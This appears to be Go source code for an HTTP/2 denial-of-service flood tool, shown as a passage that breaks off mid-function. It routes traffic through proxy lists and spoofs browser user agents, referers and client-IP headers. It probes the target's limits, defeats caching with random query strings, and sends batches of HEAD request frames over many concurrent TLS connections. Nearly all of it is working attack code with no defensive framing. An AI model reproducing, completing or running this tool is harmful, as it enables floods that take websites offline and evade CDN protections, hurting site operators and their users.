package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/url"
	"os"
	"os/signal"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const (
	HAPUS          = "\033[0m"
	MERAH          = "\033[31m"
	IJO            = "\033[32m"
	PUTIH          = "\033[37m"
	CANDY          = "\033[91m"
	PUCAT          = "\033[38;5;203m"
	PUNYAMU        = "\033[38;5;204m"
	PUNYA_LU_PUCAT = "\033[38;5;218m"
	MASA_DEPAN_NYA = "\033[97m"
)

const (
	Workers     = 500
	BatchSize   = 100
	MaxStreamID = 1<<31 - 1
	DialTimeout = 2 * time.Second
)

type BPF struct {
	UA       string
	Accept   string
	Lang     string
	Encoding string
	DNT      string
}

var PFS = []BPF{
	{
		UA:       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
		Accept:   "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
		Lang:     "en-US,en;q=0.9",
		Encoding: "gzip, deflate, br",
	},
	{
		UA:       "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
		Accept:   "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		Lang:     "en-US,en;q=0.9",
		Encoding: "gzip, deflate, br",
		DNT:      "1",
	},
}

var CBP = []string{"_", "cb", "rnd", "ts", "cache", "v", "ver", "t", "q", "s", "page", "id", "rand", "random"}
var COOKIES = []string{"session", "__cfduid", "_ga", "_gid", "visitor", "token", "cf_clearance", "__cf_bm"}

type headerItem struct {
	name, value string
}

type probeConfig struct {
	MaxPath        int
	MaxHeader      int
	Supported      map[string]bool
	HTTPVersion    string
	ValidOrigins   []string
	ValidUAs       []string
	ValidReferers  []string
	ValidEncodings []string
	ValidCache     []string
}

var ifModifiedSince = time.Now().AddDate(-1, 0, 0).Format(time.RFC1123)

var proxyPool []*url.URL
var defaultProxyScheme = "http"

func init() {
	runtime.GOMAXPROCS(runtime.NumCPU())
}

func closeOnCancel(ctx context.Context, c io.Closer) func() {
	done := make(chan struct{})
	go func() {
		select {
		case <-ctx.Done():
			c.Close()
		case <-done:
		}
	}()
	return func() {
		close(done)
	}
}

func loadProxies() {
	file, err := os.Open("proxy.txt")
	if err != nil {
		return
	}
	defer file.Close()
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.Contains(line, "://") {
			line = defaultProxyScheme + "://" + line
		}
		if u, err := url.Parse(line); err == nil && u.Host != "" {
			proxyPool = append(proxyPool, u)
		}
	}
}

func pickProxy(rng *rand.Rand) *url.URL {
	if len(proxyPool) == 0 {
		return nil
	}
	return proxyPool[rng.Intn(len(proxyPool))]
}

func randomProxy() *url.URL {
	if len(proxyPool) == 0 {
		return nil
	}
	return proxyPool[rand.Intn(len(proxyPool))]
}

func RST(rng *rand.Rand, length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b := make([]byte, length)
	for i := range b {
		b[i] = chars[rng.Intn(len(chars))]
	}
	return string(b)
}

type HpackEncoder struct {
	static  [][2]string
	dyn     [][2]string
	dynSize int
	maxSize int
}

func NewHpackEncoder() *HpackEncoder {
	return &HpackEncoder{
		static: [][2]string{
			{":authority", ""},
			{":method", "GET"},
			{":method", "POST"},
			{":path", "/"},
			{":path", "/index.html"},
			{":scheme", "http"},
			{":scheme", "https"},
			{":status", "200"},
			{":status", "204"},
			{":status", "206"},
			{":status", "304"},
			{":status", "400"},
			{":status", "404"},
			{":status", "500"},
			{"accept-charset", ""},
			{"accept-encoding", "gzip, deflate"},
			{"accept-language", ""},
			{"accept-ranges", ""},
			{"accept", ""},
			{"access-control-allow-origin", ""},
			{"age", ""},
			{"allow", ""},
			{"authorization", ""},
			{"cache-control", ""},
			{"content-disposition", ""},
			{"content-encoding", ""},
			{"content-language", ""},
			{"content-length", ""},
			{"content-location", ""},
			{"content-range", ""},
			{"content-type", ""},
			{"cookie", ""},
			{"date", ""},
			{"etag", ""},
			{"expect", ""},
			{"expires", ""},
			{"from", ""},
			{"host", ""},
			{"if-match", ""},
			{"if-modified-since", ""},
			{"if-none-match", ""},
			{"if-range", ""},
			{"if-unmodified-since", ""},
			{"last-modified", ""},
			{"link", ""},
			{"location", ""},
			{"max-forwards", ""},
			{"proxy-authenticate", ""},
			{"proxy-authorization", ""},
			{"range", ""},
			{"referer", ""},
			{"refresh", ""},
			{"retry-after", ""},
			{"server", ""},
			{"set-cookie", ""},
			{"strict-transport-security", ""},
			{"transfer-encoding", ""},
			{"user-agent", ""},
			{"vary", ""},
			{"via", ""},
			{"www-authenticate", ""},
		},
		maxSize: 4096,
	}
}

func encodeVarInt(v int, buf *bytes.Buffer) {
	for v >= 128 {
		buf.WriteByte(byte((v & 0x7f) | 0x80))
		v >>= 7
	}
	buf.WriteByte(byte(v))
}

func (e *HpackEncoder) encodeString(s string, buf *bytes.Buffer) {
	length := len(s)
	if length < 127 {
		buf.WriteByte(byte(length))
	} else {
		buf.WriteByte(0x7F)
		encodeVarInt(length-127, buf)
	}
	buf.WriteString(s)
}

func (e *HpackEncoder) findDynExact(name, value string) int {
	for i, entry := range e.dyn {
		if entry[0] == name && entry[1] == value {
			return 62 + i
		}
	}
	return 0
}

func (e *HpackEncoder) findDynName(name string) int {
	for i, entry := range e.dyn {
		if entry[0] == name {
			return 62 + i
		}
	}
	return 0
}

func (e *HpackEncoder) findStaticExact(name, value string) int {
	for i, entry := range e.static {
		if entry[0] == name && entry[1] == value {
			return i + 1
		}
	}
	return 0
}

func (e *HpackEncoder) findStaticName(name string) int {
	for i, entry := range e.static {
		if entry[0] == name {
			return i + 1
		}
	}
	return 0
}

func (e *HpackEncoder) addDyn(name, value string) {
	if e.maxSize <= 0 {
		return
	}
	sz := len(name) + len(value) + 32
	if sz > e.maxSize {
		return
	}
	for e.dynSize+sz > e.maxSize && len(e.dyn) > 0 {
		last := e.dyn[len(e.dyn)-1]
		e.dynSize -= len(last[0]) + len(last[1]) + 32
		e.dyn = e.dyn[:len(e.dyn)-1]
	}
	e.dyn = append([][2]string{{name, value}}, e.dyn...)
	e.dynSize += sz
}

func (e *HpackEncoder) shouldIndex(name, value string) bool {
	if e.maxSize <= 0 {
		return false
	}
	switch name {
	case "cookie", "if-none-match", "range", "pragma":
		return false
	case ":path":
		return len(value) < 32
	}
	return true
}

func encodeIndexed(idx int, buf *bytes.Buffer) {
	if idx < 127 {
		buf.WriteByte(0x80 | byte(idx))
	} else {
		buf.WriteByte(0xFF)
		encodeVarInt(idx-127, buf)
	}
}

func (e *HpackEncoder) EncodeHeader(name, value string, buf *bytes.Buffer) {
	if idx := e.findDynExact(name, value); idx > 0 {
		encodeIndexed(idx, buf)
		return
	}
	if idx := e.findStaticExact(name, value); idx > 0 {
		encodeIndexed(idx, buf)
		return
	}

	nameIdx := e.findStaticName(name)
	if nameIdx == 0 {
		nameIdx = e.findDynName(name)
	}

	if e.shouldIndex(name, value) {
		if nameIdx > 0 && nameIdx < 63 {
			buf.WriteByte(0x40 | byte(nameIdx))
		} else if nameIdx > 0 {
			buf.WriteByte(0x7F)
			encodeVarInt(nameIdx-63, buf)
		} else {
			buf.WriteByte(0x40)
			e.encodeString(name, buf)
		}
		e.encodeString(value, buf)
		e.addDyn(name, value)
	} else {
		if nameIdx > 0 && nameIdx < 15 {
			buf.WriteByte(byte(nameIdx))
		} else if nameIdx > 0 {
			buf.WriteByte(0x0F)
			encodeVarInt(nameIdx-15, buf)
		} else {
			buf.WriteByte(0x00)
			e.encodeString(name, buf)
		}
		e.encodeString(value, buf)
	}
}

func (e *HpackEncoder) EncodeHeaders(headers []headerItem, buf *bytes.Buffer) {
	for _, h := range headers {
		e.EncodeHeader(h.name, h.value, buf)
	}
}

var preface = []byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
var settingsAck = []byte{0x00, 0x00, 0x00, 0x04, 0x01, 0x00, 0x00, 0x00, 0x00}

func buildSettings(pairs [][2]uint32) []byte {
	length := len(pairs) * 6
	buf := make([]byte, 0, 9+length)
	buf = append(buf,
		byte(length>>16), byte(length>>8), byte(length),
		0x04, 0x00, 0x00, 0x00, 0x00, 0x00,
	)
	for _, kv := range pairs {
		buf = append(buf,
			byte(kv[0]>>8), byte(kv[0]),
			byte(kv[1]>>24), byte(kv[1]>>16), byte(kv[1]>>8), byte(kv[1]),
		)
	}
	return buf
}

var settingsFrm = buildSettings([][2]uint32{
	{0x02, 0},
	{0x05, 16777215},
})

func buildWindowUpdate(streamID, increment uint32) []byte {
	var buf [13]byte
	binary.BigEndian.PutUint32(buf[0:4], uint32(4)<<8|0x08)
	buf[4] = 0x00
	binary.BigEndian.PutUint32(buf[5:9], streamID)
	binary.BigEndian.PutUint32(buf[9:13], increment)
	return buf[:]
}

var connWindowUpdate = buildWindowUpdate(0, 0x7FFF0000)

func buildHeadersFrame(streamID uint32, payload []byte, buf *bytes.Buffer) {
	var hdr [9]byte
	n := uint32(len(payload))
	hdr[0] = byte(n >> 16)
	hdr[1] = byte(n >> 8)
	hdr[2] = byte(n)
	hdr[3] = 0x01
	hdr[4] = 0x05
	hdr[5] = byte(streamID >> 24 & 0x7f)
	hdr[6] = byte(streamID >> 16)
	hdr[7] = byte(streamID >> 8)
	hdr[8] = byte(streamID)
	buf.Write(hdr[:])
	buf.Write(payload)
}

type bufferedConn struct {
	net.Conn
	reader *bufio.Reader
}

func (b *bufferedConn) Read(p []byte) (int, error) {
	return b.reader.Read(p)
}

func dialProxyContext(ctx context.Context, proxy *url.URL, targetHost, targetPort string) (net.Conn, error) {
	proxyHost := proxy.Hostname()
	proxyPort := proxy.Port()
	scheme := strings.ToLower(proxy.Scheme)
	if proxyPort == "" {
		switch scheme {
		case "https":
			proxyPort = "443"
		case "socks5", "socks5h":
			proxyPort = "1080"
		default:
			proxyPort = "8080"
		}
	}
	proxyAddr := net.JoinHostPort(proxyHost, proxyPort)
	dialer := net.Dialer{Timeout: DialTimeout}
	raw, err := dialer.DialContext(ctx, "tcp", proxyAddr)
	if err != nil {
		return nil, err
	}
	if tcp, ok := raw.(*net.TCPConn); ok {
		tcp.SetNoDelay(true)
	}

	disarm := closeOnCancel(ctx, raw)
	defer disarm()

	raw.SetDeadline(time.Now().Add(10 * time.Second))

	if scheme == "socks5" || scheme == "socks5h" {
		if err := socks5Handshake(raw, targetHost, targetPort, proxy); err != nil {
			raw.Close()
			return nil, err
		}
		raw.SetDeadline(time.Time{})
		return raw, nil
	}

	var auth string
	if proxy.User != nil {
		user := proxy.User.Username()
		pass, _ := proxy.User.Password()
		creds := base64.StdEncoding.EncodeToString([]byte(user + ":" + pass))
		auth = "Proxy-Authorization: Basic " + creds + "\r\n"
	}

	connectReq := fmt.Sprintf("CONNECT %s:%s HTTP/1.1\r\nHost: %s:%s\r\n%s\r\n",
		targetHost, targetPort, targetHost, targetPort, auth)
	if _, err := raw.Write([]byte(connectReq)); err != nil {
		raw.Close()
		return nil, err
	}

	reader := bufio.NewReader(raw)
	statusLine, err := reader.ReadString('\n')
	if err != nil {
		raw.Close()
		return nil, err
	}
	trimmed := strings.TrimSpace(statusLine)
	parts := strings.SplitN(trimmed, " ", 3)
	if len(parts) < 2 || parts[1] != "200" {
		raw.Close()
		return nil, fmt.Errorf("proxy CONNECT failed: %s", trimmed)
	}
	for {
		h, err := reader.ReadString('\n')
		if err != nil {
			raw.Close()
			return nil, err
		}
		if h == "\r\n" || h == "\n" {
			break
		}
	}
	raw.SetDeadline(time.Time{})

	if reader.Buffered() > 0 {
		return &bufferedConn{Conn: raw, reader: reader}, nil
	}
	return raw, nil
}

func socks5Handshake(conn net.Conn, host, port string, proxyURL *url.URL) error {
	var user, pass string
	hasAuth := false
	if proxyURL.User != nil {
		user = proxyURL.User.Username()
		pass, _ = proxyURL.User.Password()
		hasAuth = true
	}

	methods := []byte{0x00}
	if hasAuth {
		methods = []byte{0x00, 0x02}
	}
	greeting := append([]byte{0x05, byte(len(methods))}, methods...)
	if _, err := conn.Write(greeting); err != nil {
		return err
	}

	resp := make([]byte, 2)
	if _, err := io.ReadFull(conn, resp); err != nil {
		return err
	}
	if resp[0] != 0x05 {
		return fmt.Errorf("bad socks5 version: %d", resp[0])
	}
	switch resp[1] {
	case 0x00:
	case 0x02:
		if !hasAuth {
			return fmt.Errorf("socks5 auth required but no creds")
		}
		authReq := []byte{0x01, byte(len(user))}
		authReq = append(authReq, []byte(user)...)
		authReq = append(authReq, byte(len(pass)))
		authReq = append(authReq, []byte(pass)...)
		if _, err := conn.Write(authReq); err != nil {
			return err
		}
		authResp := make([]byte, 2)
		if _, err := io.ReadFull(conn, authResp); err != nil {
			return err
		}
		if authResp[1] != 0x00 {
			return fmt.Errorf("socks5 auth rejected")
		}
	case 0xFF:
		return fmt.Errorf("socks5 no acceptable methods")
	default:
		return fmt.Errorf("socks5 unknown method: %d", resp[1])
	}

	portNum, _ := strconv.Atoi(port)
	req := []byte{0x05, 0x01, 0x00, 0x03, byte(len(host))}
	req = append(req, []byte(host)...)
	req = append(req, byte(portNum>>8), byte(portNum))
	if _, err := conn.Write(req); err != nil {
		return err
	}

	hdr := make([]byte, 4)
	if _, err := io.ReadFull(conn, hdr); err != nil {
		return err
	}
	if hdr[0] != 0x05 || hdr[1] != 0x00 {
		return fmt.Errorf("socks5 connect error %d", hdr[1])
	}
	var addrLen int
	switch hdr[3] {
	case 0x01:
		addrLen = 4
	case 0x03:
		lb := make([]byte, 1)
		if _, err := io.ReadFull(conn, lb); err != nil {
			return err
		}
		addrLen = int(lb[0])
	case 0x04:
		addrLen = 16
	default:
		return fmt.Errorf("socks5 bad atyp: %d", hdr[3])
	}
	discard := make([]byte, addrLen+2)
	if _, err := io.ReadFull(conn, discard); err != nil {
		return err
	}
	return nil
}

func dialTLS(ctx context.Context, host string, alpn []string, proxy *url.URL) (*tls.Conn, error) {
	var raw net.Conn
	var err error
	if proxy != nil {
		raw, err = dialProxyContext(ctx, proxy, host, "443")
	} else {
		dialer := net.Dialer{Timeout: DialTimeout}
		raw, err = dialer.DialContext(ctx, "tcp", net.JoinHostPort(host, "443"))
		if err == nil {
			if tcp, ok := raw.(*net.TCPConn); ok {
				tcp.SetNoDelay(true)
			}
		}
	}
	if err != nil {
		return nil, err
	}

	disarm := closeOnCancel(ctx, raw)
	defer disarm()

	cfg := &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         host,
		MinVersion:         tls.VersionTLS12,
		MaxVersion:         tls.VersionTLS13,
		NextProtos:         alpn,
		CipherSuites: []uint16{
			tls.TLS_AES_128_GCM_SHA256,
			tls.TLS_AES_256_GCM_SHA384,
			tls.TLS_CHACHA20_POLY1305_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
		},
	}
	raw.SetDeadline(time.Now().Add(5 * time.Second))
	c := tls.Client(raw, cfg)
	if err := c.Handshake(); err != nil {
		c.Close()
		return nil, err
	}
	raw.SetDeadline(time.Time{})
	return c, nil
}

type probeConn struct {
	conn  *tls.Conn
	host  string
	proxy *url.URL
}

func (p *probeConn) ensure() error {
	if p.conn != nil {
		return nil
	}
	c, err := dialTLS(context.Background(), p.host, []string{"http/1.1"}, p.proxy)
	if err != nil {
		return err
	}
	p.conn = c
	return nil
}

func (p *probeConn) close() {
	if p.conn != nil {
		p.conn.Close()
		p.conn = nil
	}
}

func (p *probeConn) request(method, path string, headers []headerItem) (int, error) {
	if err := p.ensure(); err != nil {
		return 0, err
	}
	p.conn.SetDeadline(time.Now().Add(8 * time.Second))

	var buf bytes.Buffer
	buf.WriteString(method)
	buf.WriteByte(' ')
	buf.WriteString(path)
	buf.WriteString(" HTTP/1.1\r\n")
	buf.WriteString("host: ")
	buf.WriteString(p.host)
	buf.WriteString("\r\n")
	for _, h := range headers {
		buf.WriteString(h.name)
		buf.WriteString(": ")
		buf.WriteString(h.value)
		buf.WriteString("\r\n")
	}
	buf.WriteString("connection: keep-alive\r\n\r\n")

	if _, err := p.conn.Write(buf.Bytes()); err != nil {
		p.close()
		return 0, err
	}

	reader := bufio.NewReader(p.conn)
	statusLine, err := reader.ReadString('\n')
	if err != nil {
		p.close()
		return 0, err
	}
	line := strings.TrimSpace(statusLine)
	parts := strings.SplitN(line, " ", 3)
	if len(parts) < 2 || !strings.HasPrefix(parts[0], "HTTP/") {
		p.close()
		return 0, fmt.Errorf("bad status: %q", line)
	}
	status, err := strconv.Atoi(parts[1])
	if err != nil {
		p.close()
		return 0, err
	}
	for {
		h, err := reader.ReadString('\n')
		if err != nil {
			p.close()
			return status, nil
		}
		if h == "\r\n" || h == "\n" {
			break
		}
	}
	return status, nil
}

func http1Status(status int) bool {
	return status == 200 || status == 201 || status == 204 ||
		status == 301 || status == 302 || status == 303 || status == 304 ||
		status == 307 || status == 308
}

func PMP(host, path string, proxy *url.URL) int {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	sizes := []int{64, 128, 256, 512, 1024, 2048, 4096, 8192}
	berhasil := 0
	for _, size := range sizes {
		testPath := path + "?big=" + strings.Repeat("x", size)
		st, err := pc.request("HEAD", testPath, []headerItem{{"user-agent", "Mozilla/5.0"}})
		if err != nil {
			break
		}
		if http1Status(st) {
			berhasil = size
		} else if st == 400 || st == 413 || st == 414 {
			break
		} else {
			break
		}
	}
	return berhasil
}

func PMH(host, path string, proxy *url.URL) int {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	sizes := []int{512, 1024, 2048, 4096, 8192, 16384}
	berhasil := 0
	for _, size := range sizes {
		h := []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"x-large-data", strings.Repeat("x", size)},
		}
		st, err := pc.request("HEAD", path, h)
		if err != nil {
			break
		}
		if http1Status(st) {
			berhasil = size
		} else if st == 400 || st == 413 || st == 431 {
			break
		} else {
			break
		}
	}
	return berhasil
}

func PHR(host, path string, proxy *url.URL) map[string]bool {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	names := []string{
		"x-original-url",
		"x-forwarded-host",
		"x-request-id",
		"cdn-loop",
		"cf-connecting-ip",
		"true-client-ip",
	}
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	fake := fmt.Sprintf("%d.%d.%d.%d", rng.Intn(256), rng.Intn(256), rng.Intn(256), rng.Intn(256))
	result := make(map[string]bool)
	for _, h := range names {
		var v string
		switch h {
		case "x-original-url":
			v = "/" + RST(rng, 8)
		case "x-forwarded-host":
			v = host
		case "x-request-id":
			v = strconv.FormatInt(rng.Int63(), 16)
		case "cdn-loop":
			v = "cloudflare"
		case "cf-connecting-ip", "true-client-ip":
			v = fake
		}
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{h, v},
		})
		if err != nil {
			result[h] = false
			continue
		}
		result[h] = http1Status(st)
	}
	return result
}

func HSUPPORT(host string, proxy *url.URL) string {
	c, err := dialTLS(context.Background(), host, []string{"h2", "http/1.1"}, proxy)
	if err != nil {
		return "unknown"
	}
	defer c.Close()
	proto := c.ConnectionState().NegotiatedProtocol
	switch proto {
	case "h2":
		return "H2"
	case "http/1.1":
		return "H1"
	}
	return "H3"
}

func ORIGIN(host, path string, proxy *url.URL) []string {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	candidates := []string{
		"https://" + host,
		"https://www.google.com",
		"https://www.bing.com",
		"https://www.yahoo.com",
		"",
	}
	var valid []string
	for _, origin := range candidates {
		h := []headerItem{{"user-agent", "Mozilla/5.0"}}
		if origin != "" {
			h = append(h, headerItem{"origin", origin})
		}
		st, err := pc.request("HEAD", path, h)
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, origin)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "https://"+host)
	}
	return valid
}

func UA_TEST(host, path string, proxy *url.URL) []string {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	uas := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:136.0) Gecko/20100101 Firefox/136.0",
	}
	var valid []string
	for _, ua := range uas {
		st, err := pc.request("HEAD", path, []headerItem{{"user-agent", ua}})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, ua)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, uas[0])
	}
	return valid
}

func REFFERER(host, path string, proxy *url.URL) []string {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	refs := []string{
		"https://" + host + "/",
		"https://www.google.com/search?q=" + host,
		"https://www.bing.com/search?q=" + host,
		"https://www.yahoo.com/search?p=" + host,
		"",
	}
	var valid []string
	for _, ref := range refs {
		h := []headerItem{{"user-agent", "Mozilla/5.0"}}
		if ref != "" {
			h = append(h, headerItem{"referer", ref})
		}
		st, err := pc.request("HEAD", path, h)
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, ref)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "https://"+host+"/")
	}
	return valid
}

func ENCOD(host, path string, proxy *url.URL) []string {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	encs := []string{"gzip, deflate, br", "gzip, deflate", "gzip", "br", "identity"}
	var valid []string
	for _, enc := range encs {
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"accept-encoding", enc},
		})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, enc)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "gzip, deflate, br")
	}
	return valid
}

func CACH(host, path string, proxy *url.URL) []string {
	pc := &probeConn{host: host, proxy: proxy}
	defer pc.close()
	ccs := []string{"no-cache", "no-store", "max-age=0", "must-revalidate"}
	var valid []string
	for _, cc := range ccs {
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"cache-control", cc},
		})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, cc)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "no-cache")
	}
	return valid
}

type H2Conn struct {
	tlsConn  *tls.Conn
	encoder  *HpackEncoder
	writeMu  sync.Mutex
	streamID uint32
	closed   int32
}

func openH2Conn(ctx context.Context, host string, proxy *url.URL) (*H2Conn, error) {
	c, err := dialTLS(ctx, host, []string{"h2"}, proxy)
	if err != nil {
		return nil, err
	}

	disarm := closeOnCancel(ctx, c)
	defer disarm()

	if c.ConnectionState().NegotiatedProtocol != "h2" {
		c.Close()
		return nil, fmt.Errorf("alpn h2 refused")
	}
	if _, err := c.Write(preface); err != nil {
		c.Close()
		return nil, err
	}
	if _, err := c.Write(settingsFrm); err != nil {
		c.Close()
		return nil, err
	}

	c.SetReadDeadline(time.Now().Add(5 * time.Second))
	var hdr [9]byte
	if _, err := io.ReadFull(c, hdr[:]); err != nil {
		c.Close()
		return nil, err
	}
	length := binary.BigEndian.Uint32(hdr[0:4]) >> 8
	if hdr[3] != 0x04 {
		c.Close()
		return nil, fmt.Errorf("expected SETTINGS got %d", hdr[3])
	}

	maxEncoderTable := 4096
	if length > 0 {
		payload := make([]byte, length)
		if _, err := io.ReadFull(c, payload); err != nil {
			c.Close()
			return nil, err
		}
		for i := 0; i+6 <= len(payload); i += 6 {
			id := binary.BigEndian.Uint16(payload[i : i+2])
			val := binary.BigEndian.Uint32(payload[i+2 : i+6])
			if id == 0x01 && int(val) < maxEncoderTable {
				maxEncoderTable = int(val)
			}
		}
	}

	if _, err := c.Write(settingsAck); err != nil {
		c.Close()
		return nil, err
	}
	if _, err := c.Write(connWindowUpdate); err != nil {
		c.Close()
		return nil, err
	}
	c.SetReadDeadline(time.Time{})

	enc := NewHpackEncoder()
	enc.maxSize = maxEncoderTable

	return &H2Conn{
		tlsConn: c,
		encoder: enc,
	}, nil
}

func (c *H2Conn) isClosed() bool { return atomic.LoadInt32(&c.closed) == 1 }

func (c *H2Conn) close() {
	if atomic.CompareAndSwapInt32(&c.closed, 0, 1) {
		c.tlsConn.Close()
	}
}

func (c *H2Conn) nextStreamID() uint32 {
	for {
		cur := atomic.LoadUint32(&c.streamID)
		var next uint32
		if cur == 0 || cur+2 > MaxStreamID {
			next = 1
		} else {
			next = cur + 2
		}
		if atomic.CompareAndSwapUint32(&c.streamID, cur, next) {
			return next
		}
	}
}

func (c *H2Conn) drain(ctx context.Context) {
	hdr := make([]byte, 9)
	buf := make([]byte, 65536)

	for ctx.Err() == nil && !c.isClosed() {
		c.tlsConn.SetReadDeadline(time.Now().Add(30 * time.Second))
		if _, err := io.ReadFull(c.tlsConn, hdr); err != nil {
			c.close()
			return
		}
		length := binary.BigEndian.Uint32(hdr[0:4]) >> 8
		ftype := hdr[3]
		flags := hdr[4]

		var payload []byte
		if length > 0 {
			if length > uint32(len(buf)) {
				remaining := length
				for remaining > 0 {
					chunk := remaining
					if chunk > uint32(len(buf)) {
						chunk = uint32(len(buf))
					}
					if _, err := io.ReadFull(c.tlsConn, buf[:chunk]); err != nil {
						c.close()
						return
					}
					remaining -= chunk
				}
			} else {
				payload = buf[:length]
				if _, err := io.ReadFull(c.tlsConn, payload); err != nil {
					c.close()
					return
				}
			}
		}

		switch ftype {
		case 0x04:
			if flags&0x01 == 0 {
				c.writeMu.Lock()
				c.tlsConn.Write(settingsAck)
				c.writeMu.Unlock()
			}
		case 0x06:
			if flags&0x01 == 0 && len(payload) == 8 {
				var pong [17]byte
				binary.BigEndian.PutUint32(pong[0:4], 8<<8|0x06)
				pong[4] = 0x01
				copy(pong[9:17], payload)
				c.writeMu.Lock()
				c.tlsConn.Write(pong[:])
				c.writeMu.Unlock()
			}
		case 0x07:
			c.close()
			return
		}
	}
}

func (c *H2Conn) sendBatch(payloads [][]byte) error {
	if c.isClosed() {
		return fmt.Errorf("closed")
	}
	var buf bytes.Buffer
	for _, p := range payloads {
		sid := c.nextStreamID()
		buildHeadersFrame(sid, p, &buf)
	}
	c.writeMu.Lock()
	c.tlsConn.SetWriteDeadline(time.Now().Add(5 * time.Second))
	_, err := c.tlsConn.Write(buf.Bytes())
	c.tlsConn.SetWriteDeadline(time.Time{})
	c.writeMu.Unlock()
	if err != nil {
		c.close()
	}
	return err
}

func pick(rng *rand.Rand, s []string) string {
	if len(s) == 0 {
		return ""
	}
	return s[rng.Intn(len(s))]
}

func generateRequest(rng *rand.Rand, host, path, cookie string, cfg probeConfig) []headerItem {
	ua := pick(rng, cfg.ValidUAs)
	enc := pick(rng, cfg.ValidEncodings)
	cc := pick(rng, cfg.ValidCache)
	origin := pick(rng, cfg.ValidOrigins)

	final := path
	switch rng.Intn(3) {
	case 0:
	case 1:
		if strings.HasSuffix(final, "/") {
			final += "/"
		} else {
			final += "//"
		}
	case 2:
		if strings.HasSuffix(final, "/") {
			final += "./"
		} else {
			final += "/./"
		}
	}

	var q strings.Builder
	n := 1 + rng.Intn(2)
	for i := 0; i < n; i++ {
		if i > 0 {
			q.WriteByte('&')
		}
		key := CBP[rng.Intn(len(CBP))]
		val := strconv.FormatInt(rng.Int63(), 10)
		q.WriteString(key)
		q.WriteByte('=')
		q.WriteString(val)
	}
	if rng.Intn(100) < 40 {
		q.WriteString("&big=")
		q.WriteString(RST(rng, 10+rng.Intn(21)))
	}
	if rng.Intn(10) == 0 {
		q.WriteByte('&')
		q.WriteString(RST(rng, 8))
		q.WriteByte('=')
		q.WriteString(RST(rng, 12))
	}
	final += "?" + q.String()

	h := []headerItem{
		{":method", "HEAD"},
		{":scheme", "https"},
		{":path", final},
		{":authority", host},
		{"user-agent", ua},
		{"accept", PFS[rng.Intn(len(PFS))].Accept},
		{"accept-language", "en-US,en;q=0.9"},
		{"accept-encoding", enc},
		{"cache-control", cc},
		{"upgrade-insecure-requests", "1"},
		{"sec-fetch-mode", "navigate"},
		{"sec-fetch-dest", "document"},
	}

	if origin != "" {
		h = append(h, headerItem{"origin", origin})
	}

	ref := origin
	if ref == "https://www.google.com" {
		ref = "https://www.google.com/search?q=" + host
	} else if ref == "https://www.bing.com" {
		ref = "https://www.bing.com/search?q=" + host
	} else if ref == "https://www.yahoo.com" {
		ref = "https://www.yahoo.com/search?p=" + host
	} else if ref == "https://"+host {
		ref = "https://" + host + "/"
	}
	if ref != "" {
		h = append(h, headerItem{"referer", ref})
	}

	if origin == "https://"+host {
		h = append(h, headerItem{"sec-fetch-site", "same-origin"})
	} else {
		h = append(h, headerItem{"sec-fetch-site", "cross-site"})
	}

	if rng.Intn(3) == 0 {
		h = append(h, headerItem{"if-modified-since", ifModifiedSince})
	}
	if rng.Intn(4) == 0 {
		h = append(h, headerItem{"if-none-match", `"` + RST(rng, 16) + `"`})
	}
	if rng.Intn(3) == 0 {
		h = append(h, headerItem{"pragma", "no-cache"})
	}

	var cookies []string
	if cookie != "" {
		cookies = append(cookies, cookie)
	}
	for _, name := range COOKIES {
		if rng.Intn(2) == 0 {
